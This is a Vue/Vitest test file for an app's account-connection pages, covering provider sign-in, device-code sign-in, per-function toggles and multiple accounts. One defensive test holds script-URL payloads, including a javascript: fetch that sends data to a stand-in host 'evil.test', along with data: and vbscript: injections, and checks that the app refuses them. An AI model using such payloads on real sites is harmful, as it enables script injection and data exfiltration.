/**
 * The connect pages: the rules (whose connection, the fn switches over the defaults, the nav entries), the store's
 * changes, and the page at its own address over the fake stores.
 */
import { flushPromises, mount } from '@vue/test-utils';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { createMemoryHistory } from 'vue-router';
import { ActorId, ConnectionId, SystemName, type ConnectPage } from '@fnloom/core';
import App from '../app/App.vue';
import { navEntries } from '../app/nav.ts';
import { ROUTES } from '../app/routes.ts';
import { createAppRouter } from '../app/router.ts';
import { fakeChat, fakeChatApi } from '../chat/test/fakes.ts';
import { STORES } from '../state/stores.ts';
import { CALENDAR_DECL, calendarConnection, codeAnswer, fakeConnectionsApi } from '../test/connections.ts';
import { fakeCaller, fakeStores, tokens } from '../test/fakes.ts';
import { fakePickerApi } from '../test/pickers.ts';
import { accountTitle, codeFirst, connectedAs, connectNav, fnRows, pageConnections, pickedSettings, settingsPicks, withFnOption } from './logic.ts';
import { ConnectionsStore } from './store.ts';

const CALENDAR = SystemName.parse('calendar');
const page = (change: Partial<ConnectPage> = {}): ConnectPage => ({ system: CALENDAR, decl: CALENDAR_DECL, ready: true, connections: [], ...change });

afterEach(() => { document.body.innerHTML = ''; vi.restoreAllMocks(); });

describe('connect rules', () => {
  it('puts the code first on plain http at a network address, where fnloom.com can’t send the browser back', () => {
    expect(codeFirst({ protocol: 'http:', hostname: '192.168.1.20' })).toBe(true);
    expect(codeFirst({ protocol: 'http:', hostname: '100.101.102.103' })).toBe(true);
    expect(codeFirst({ protocol: 'http:', hostname: 'hub.tailnet.ts.net' })).toBe(true);
    expect(codeFirst({ protocol: 'http:', hostname: 'localhost' })).toBe(false);
    expect(codeFirst({ protocol: 'http:', hostname: '127.0.0.1' })).toBe(false);
    expect(codeFirst({ protocol: 'https:', hostname: '192.168.1.20' })).toBe(false);
  });

  it('tells the person’s own connection from the ones shared with them', () => {
    const mine = calendarConnection('act_me', { updatedAt: 5 });
    const old = calendarConnection('act_me', { id: calendarConnection('act_old').id, updatedAt: 1 });
    const bobs = calendarConnection('act_bob');
    const split = pageConnections(page({ connections: [old, bobs, mine] }), ActorId.parse('act_me'));
    expect(split.own).toBe(mine);
    expect(split.shared).toEqual([bobs]);
  });

  it('takes each fn’s default until the person changes it, and writes every fn on a change', () => {
    const rows = fnRows(page(), calendarConnection('act_me', { fns: { delete_event: { on: true, ask: true } } }));
    expect(rows.map((r) => [r.local, r.option.on, r.option.ask, r.changed])).toEqual([
      ['list_events', true, false, false], ['create_event', true, true, false], ['delete_event', true, true, true],
    ]);
    expect(withFnOption(rows, 'create_event', { ask: false })).toEqual({
      list_events: { on: true, ask: false }, create_event: { on: true, ask: false }, delete_event: { on: true, ask: true },
    });
  });

  it('adds a nav entry per page after Context, lit on its own page', () => {
    const user = tokens().user;
    const entries = navEntries({ name: ROUTES.connect, params: { system: 'calendar' } }, user, { inbox: 0, admin: 0 }, connectNav([page()]));
    expect(entries.map((e) => e.id)).toEqual(['chat', 'inbox', 'resources', 'context', 'connect-calendar', 'data', 'my-fns', 'vault', 'admin', 'guides', 'settings']);
    expect(entries.find((e) => e.active)?.id).toBe('connect-calendar');
    expect(entries.find((e) => e.id === 'connect-calendar')?.icon).toBe('calendar');
  });
});

const CALENDARS = [{ value: 'primary', label: 'Ada', hint: 'Primary' }, { value: 'team', label: 'Team' }];

describe('settings pickers', () => {
  const settings = { name: 'obj', props: {
    calendars: { type: { name: 'optional', generic: { T: { name: 'list', generic: { V: { name: 'text' } } } } } },
    defaultCalendar: { type: { name: 'optional', generic: { T: { name: 'text' } } }, docs: 'Where new events go.' },
  } };

  it('picks each field from the account’s values, many for a list and one otherwise, only when every field has them', () => {
    const picks = settingsPicks(settings, { calendars: CALENDARS, defaultCalendar: CALENDARS });
    expect(picks?.map((pick) => [pick.key, pick.label, pick.many, pick.hint])).toEqual([['calendars', 'Calendars', true, ''], ['defaultCalendar', 'Default calendar', false, 'Where new events go.']]);
    expect(settingsPicks(settings, { calendars: CALENDARS })).toBeUndefined();
    expect(settingsPicks(settings, undefined)).toBeUndefined();
    if (picks === undefined) { throw new Error('no picks'); }
    expect(pickedSettings(picks, { calendars: ['primary', 'team'], defaultCalendar: ['team'] })).toEqual({ calendars: ['primary', 'team'], defaultCalendar: 'team' });
    expect(pickedSettings(picks, { calendars: [], defaultCalendar: [] })).toEqual({});
  });
});

describe('ConnectionsStore', () => {
  it('keeps the stored connection after a change, and drops it on disconnect', async () => {
    const api = fakeConnectionsApi({ connections: [calendarConnection('act_me')] });
    const store = new ConnectionsStore(api);
    await store.load();
    const own = store.page(CALENDAR)?.connections[0];
    if (own === undefined) { throw new Error('no connection'); }
    const done = await store.update({ connection: own.id, share: { visibility: 'public', with: [] } });
    expect(done.ok && done.value.share.visibility).toBe('public');
    expect(store.page(CALENDAR)?.connections[0]?.share.visibility).toBe('public');
    await store.disconnect(own.id);
    expect(store.page(CALENDAR)?.connections).toEqual([]);
    expect(api.disconnect.calls).toEqual([[{ connection: own.id }]]);
  });
});

/** Mount the app at a connect page, signed in as Ada, over a hub with `connect` as its one page. */
async function visit(connect: Partial<ConnectPage>, multiUser = false, signInUrl?: string, ways?: { fnloom: boolean; hub: boolean; why?: string }) {
  const fakes = fakeStores({ signedIn: true });
  const api = { ...fakeChatApi(), ...fakePickerApi(multiUser), ...fakeConnectionsApi(connect) };
  if (signInUrl !== undefined) { api.connect = fakeCaller<'connect'>(() => Promise.resolve({ url: signInUrl })); }
  if (ways !== undefined) { api.signInWays = fakeCaller<'signInWays'>(() => Promise.resolve(ways)); }
  const { chat } = fakeChat({ api });
  const stores = { ...fakes.stores, chat };
  const router = createAppRouter(stores.session, createMemoryHistory());
  await router.push('/connect/calendar');
  await router.isReady();
  const app = mount(App, { attachTo: document.body, global: { plugins: [router], provide: { [STORES]: stores } } });
  await flushPromises();
  return { api, app };
}

const testid = (id: string): HTMLElement | null => document.querySelector(`[data-testid="${id}"]`);

describe('the connect page', () => {
  it('says when an admin hasn’t set it up, and can’t connect yet', async () => {
    const { app } = await visit({ ready: false });
    expect(testid('connect-not-ready')?.textContent).toContain('hasn\'t set up Calendar');
    expect(testid('connect-start')?.hasAttribute('disabled')).toBe(true);
    expect(testid('nav-connect-calendar')).not.toBeNull();
    app.unmount();
  });

  it('sends the person to the provider’s sign-in', async () => {
    const assign = vi.spyOn(window.location, 'assign').mockImplementation(() => undefined);
    const { api, app } = await visit({});
    testid('connect-start')?.click();
    await flushPromises();
    expect(api.connect.calls).toEqual([[{ system: CALENDAR }]]);
    expect(assign).toHaveBeenCalledWith('https://accounts.example.com/sign-in');
    app.unmount();
  });

  it('offers a provider sign-in through fnloom.com, and through this hub’s own app when it has one', async () => {
    const assign = vi.spyOn(window.location, 'assign').mockImplementation(() => undefined);
    const decl = { ...CALENDAR_DECL, how: { flow: 'provider' as const, provider: 'google' as const, scopes: ['https://www.googleapis.com/auth/calendar'] } };
    const both = await visit({ decl }, false, undefined, { fnloom: true, hub: true });
    expect(both.api.signInWays.calls).toEqual([[{ provider: 'google', scopes: ['https://www.googleapis.com/auth/calendar'] }]]);
    expect(testid('connect-start')).toBeNull();
    expect(testid('connect-fnloom')?.textContent).toContain('Connect through fnloom.com');
    expect(testid('connect-hub')?.textContent).toContain('Use this hub’s Google app');
    expect(testid('connect-sealed')?.textContent).toContain('only this hub can read it');
    testid('connect-hub')?.click();
    await flushPromises();
    expect(both.api.connect.calls).toEqual([[{ system: CALENDAR, via: 'hub' }]]);
    expect(assign).toHaveBeenCalledWith('https://accounts.example.com/sign-in');
    testid('connect-fnloom')?.click();
    await flushPromises();
    expect(both.api.connect.calls.at(-1)).toEqual([{ system: CALENDAR, via: 'fnloom' }]);
    both.app.unmount();

    // no app of its own: the one button, and the hub picks the way
    const one = await visit({ decl });
    expect(testid('connect-hub')).toBeNull();
    testid('connect-fnloom')?.click();
    await flushPromises();
    expect(one.api.connect.calls).toEqual([[{ system: CALENDAR }]]);
    one.app.unmount();
  });

  it('signs in with a code: the code, a copy button, the link and its QR code, waiting, then connected', async () => {
    const decl = { ...CALENDAR_DECL, how: { flow: 'provider' as const, provider: 'google' as const, scopes: ['https://www.googleapis.com/auth/calendar'] } };
    codeAnswer.now = { status: 'waiting' };
    const { api, app } = await visit({ decl });
    // on this computer (localhost) the usual sign-in comes first, the code second
    const buttons = [...document.querySelectorAll('[data-testid^="connect-"]')].map((b) => b.getAttribute('data-testid')).filter((id) => id === 'connect-fnloom' || id === 'connect-code');
    expect(buttons).toEqual(['connect-fnloom', 'connect-code']);
    expect(testid('connect-code-why')).toBeNull();
    vi.useFakeTimers({ toFake: ['setTimeout', 'clearTimeout'] });
    testid('connect-code')?.click();
    await vi.advanceTimersByTimeAsync(0);
    expect(api.connectCode.calls).toEqual([[{ system: CALENDAR }]]);
    expect(testid('code-value')?.textContent).toBe('BCDF-GHJK');
    expect(testid('code-link')?.getAttribute('href')).toBe('https://fnloom.com/connect/code?code=BCDF-GHJK');
    expect(testid('code-link')?.textContent).toContain('fnloom.com/connect/code');
    expect(testid('code-waiting')?.textContent).toContain('Waiting for you to sign in');
    await vi.advanceTimersByTimeAsync(2000);
    expect(api.connectCodeStatus.calls).toEqual([[{ id: 'cnx_code1' }]]);
    codeAnswer.now = { status: 'connected', connection: calendarConnection('act_ada', { id: ConnectionId.parse('cnx_code1'), account: { label: 'ada@example.com' } }) };
    await vi.advanceTimersByTimeAsync(2000);
    expect(testid('code-connected')?.textContent).toContain('Connected as ada@example.com');
    // connected: no more asking
    await vi.advanceTimersByTimeAsync(10_000);
    expect(api.connectCodeStatus.calls).toHaveLength(2);
    expect(api.cancelConnectCode.calls).toEqual([]);
    vi.useRealTimers();
    app.unmount();
  });

  it('cancels a code sign-in that is waiting, and reconnects an account with its id', async () => {
    const decl = { ...CALENDAR_DECL, how: { flow: 'provider' as const, provider: 'google' as const, scopes: ['https://www.googleapis.com/auth/calendar'] } };
    codeAnswer.now = { status: 'waiting' };
    const expired = calendarConnection('act_ada', { status: 'expired' });
    const { api, app } = await visit({ decl, connections: [expired] });
    testid('connect-code')?.click();
    await flushPromises();
    expect(testid('connect-code')?.textContent).toContain('Reconnect with a code');
    expect(api.connectCode.calls).toEqual([[{ system: CALENDAR, renew: expired.id }]]);
    testid('code-cancel')?.click();
    await flushPromises();
    expect(api.cancelConnectCode.calls).toEqual([[{ id: 'cnx_code1' }]]);
    expect(testid('code-value')).toBeNull();
    app.unmount();
  });

  it('says a provider sign-in needs setting up when neither fnloom.com nor an own app can sign in', async () => {
    const decl = { ...CALENDAR_DECL, how: { flow: 'provider' as const, provider: 'google' as const, scopes: ['https://www.googleapis.com/auth/calendar'] } };
    const off = await visit({ decl }, false, undefined, { fnloom: false, hub: false, why: 'fnloom Connect is turned off on this hub (FNLOOM_CONNECT_SERVICE=off).' });
    expect(testid('connect-needs-setup')?.textContent).toContain('FNLOOM_CONNECT_SERVICE=off');
    expect(testid('connect-needs-setup')?.textContent).toContain('Sign-in apps');
    expect(testid('connect-fnloom')).toBeNull();
    expect(testid('connect-hub')).toBeNull();
    // a calendar's scopes can go through fnloom.com: no own-app guide
    expect(testid('connect-own-app-guide')).toBeNull();
    off.app.unmount();
  });

  it('links the "Use your own Google app" guide when a system\'s scope is restricted (Gmail)', async () => {
    const decl = { ...CALENDAR_DECL, title: 'Gmail', how: { flow: 'provider' as const, provider: 'google' as const, scopes: ['https://www.googleapis.com/auth/gmail.modify'] } };
    const why = 'fnloom.com never signs in to Google with https://www.googleapis.com/auth/gmail.modify (a restricted scope); it needs the hub\'s own Google app.';
    const gmail = await visit({ decl }, false, undefined, { fnloom: false, hub: false, why });
    expect(testid('connect-needs-setup')?.textContent).toContain('restricted scope');
    const link = testid('connect-own-app-guide');
    expect(link?.getAttribute('href')).toBe('https://github.com/fnloom/fnloom/blob/main/docs/connect.md#use-your-own-google-app');
    expect(link?.textContent).toBe('Use your own Google app');
    gmail.app.unmount();
  });

  it('never follows a script or data sign-in address a system sent (H2)', async () => {
    const assign = vi.spyOn(window.location, 'assign').mockImplementation(() => undefined);
    for (const url of ['javascript:fetch(`//evil.test/?t=${localStorage.length}`)', 'JavaScript:alert(1)', 'data:text/html,<script>alert(1)</script>', 'vbscript:msgbox(1)']) {
      const { app } = await visit({}, false, url);
      testid('connect-start')?.click();
      await flushPromises();
      expect(testid('connect-problem')?.textContent).toContain('isn’t a web address');
      app.unmount();
    }
    expect(assign).not.toHaveBeenCalled();
  });

  it('switches a fn and shows sharing only on a hub with several people', async () => {
    const own = calendarConnection('act_ada');
    const single = await visit({ connections: [own] });
    expect(testid('connection-account')?.textContent).toContain('act_ada@example.com');
    expect(testid('connection-sharing')).toBeNull();
    const deleteOn = document.querySelector<HTMLButtonElement>('[data-testid="connection-fn-delete_event"] [data-testid="fn-on"] button');
    deleteOn?.click();
    await flushPromises();
    expect(single.api.updateConnection.calls[0]?.[0].fns?.['delete_event']).toEqual({ on: true, ask: true });
    single.app.unmount();

    const multi = await visit({ connections: [own] }, true);
    expect(testid('connection-sharing')).not.toBeNull();
    multi.app.unmount();
  });

  it('picks the settings from the account’s own calendars and saves each pick', async () => {
    const own = calendarConnection('act_ada', { account: { label: 'ada@example.com', choices: { defaultCalendar: CALENDARS } } });
    const { api, app } = await visit({ connections: [own] });
    const box = testid('settings-defaultCalendar');
    expect(box).not.toBeNull();
    box?.querySelector('input')?.dispatchEvent(new Event('focus'));
    await flushPromises();
    const team = [...document.querySelectorAll<HTMLElement>('[data-testid="picker-option"]')].find((o) => o.textContent.includes('Team'));
    team?.dispatchEvent(new MouseEvent('mousedown', { bubbles: true }));
    await flushPromises();
    expect(api.updateConnection.calls[0]?.[0].settings).toEqual({ defaultCalendar: 'team' });
    app.unmount();
  });
});

describe('several accounts per person', () => {
  const ada = (id: string, label: string, change: Partial<Parameters<typeof calendarConnection>[1]> = {}) =>
    calendarConnection('act_ada', { id: ConnectionId.parse(id), account: { label }, ...change });

  it('lists the person’s accounts, the default first, and edits the default until another is chosen', () => {
    const work = ada('cnx_work', 'ada@work.example', { isDefault: true, createdAt: 2 });
    const home = ada('cnx_home', 'ada@home.example', { createdAt: 1, updatedAt: 9 });
    const split = pageConnections(page({ connections: [home, work] }), ActorId.parse('act_ada'));
    expect(split.accounts.map((c) => c.id)).toEqual(['cnx_work', 'cnx_home']);
    expect(split.own?.id).toBe('cnx_work');
    expect(pageConnections(page({ connections: [home, work] }), ActorId.parse('act_ada'), home.id).own?.id).toBe('cnx_home');
    expect(connectedAs([work, home])).toBe('ada@work.example unless you name another account');
    expect(connectedAs([{ ...work, name: 'work' }])).toBe('work (ada@work.example)');
    expect(connectedAs([{ ...work, status: 'expired' }, home])).toBeUndefined();
    expect([accountTitle({ ...home, name: 'Personal' }), accountTitle(home)]).toEqual(['Personal', 'ada@home.example']);
  });

  it('shows every account with its default, and makes another the default, names it and disconnects it', async () => {
    const work = ada('cnx_work', 'ada@work.example', { isDefault: true, createdAt: 2 });
    const home = ada('cnx_home', 'ada@home.example', { createdAt: 3 });
    const { api, app } = await visit({ connections: [work, home] });
    const rows = [...document.querySelectorAll<HTMLElement>('[data-testid="connection-account-row"]')];
    expect(rows.map((row) => row.dataset['account'])).toEqual(['ada@work.example', 'ada@home.example']);
    expect(rows[0]?.querySelector('[data-testid="connection-account-default"]')).not.toBeNull();
    expect(rows[1]?.querySelector('[data-testid="connection-account-default"]')).toBeNull();
    expect(testid('connect-start-add')?.textContent).toContain('Add another account');

    // choosing the other account shows its own settings
    rows[1]?.querySelector<HTMLButtonElement>('.pick')?.click();
    await flushPromises();
    expect(document.body.textContent).toContain('Settings for ada@home.example');

    // its menu: make it the default
    rows[1]?.querySelector<HTMLButtonElement>('[data-testid="connection-account-menu"]')?.click();
    await flushPromises();
    [...document.querySelectorAll<HTMLElement>('[role="menuitem"]')].find((item) => item.textContent.includes('Make default'))?.click();
    await flushPromises();
    expect(api.updateConnection.calls.at(-1)?.[0]).toEqual({ connection: 'cnx_home', isDefault: true });
    expect(document.querySelector('[data-account="ada@home.example"] [data-testid="connection-account-default"]')).not.toBeNull();

    // name it
    document.querySelector<HTMLButtonElement>('[data-account="ada@home.example"] [data-testid="connection-account-menu"]')?.click();
    await flushPromises();
    [...document.querySelectorAll<HTMLElement>('[role="menuitem"]')].find((item) => item.textContent.includes('Name it'))?.click();
    await flushPromises();
    const input = document.querySelector<HTMLInputElement>('[data-testid="connection-account-name"] input') ?? document.querySelector<HTMLInputElement>('input[placeholder="ada@home.example"]');
    if (input === null) throw new Error('no name field');
    input.value = 'Personal';
    input.dispatchEvent(new Event('input'));
    testid('connection-account-save')?.click();
    await flushPromises();
    expect(api.updateConnection.calls.at(-1)?.[0]).toEqual({ connection: 'cnx_home', name: 'Personal' });

    // disconnect the work account: the other stays
    document.querySelector<HTMLButtonElement>('[data-account="ada@work.example"] [data-testid="connection-account-menu"]')?.click();
    await flushPromises();
    [...document.querySelectorAll<HTMLElement>('[role="menuitem"]')].find((item) => item.textContent.includes('Disconnect'))?.click();
    await flushPromises();
    expect(api.disconnect.calls.at(-1)?.[0]).toEqual({ connection: 'cnx_work' });
    expect(testid('connection-accounts')).toBeNull();
    expect(testid('connection-account')?.textContent).toContain('Personal');
    app.unmount();
  });

  it('adds another account through the same sign-in once one is connected', async () => {
    const assign = vi.spyOn(window.location, 'assign').mockImplementation(() => undefined);
    const { api, app } = await visit({ connections: [ada('cnx_work', 'ada@work.example', { isDefault: true })] });
    expect(testid('connect-start')).toBeNull();
    testid('connect-start-add')?.click();
    await flushPromises();
    expect(api.connect.calls).toEqual([[{ system: CALENDAR }]]);
    expect(assign).toHaveBeenCalledWith('https://accounts.example.com/sign-in');
    app.unmount();
  });
});
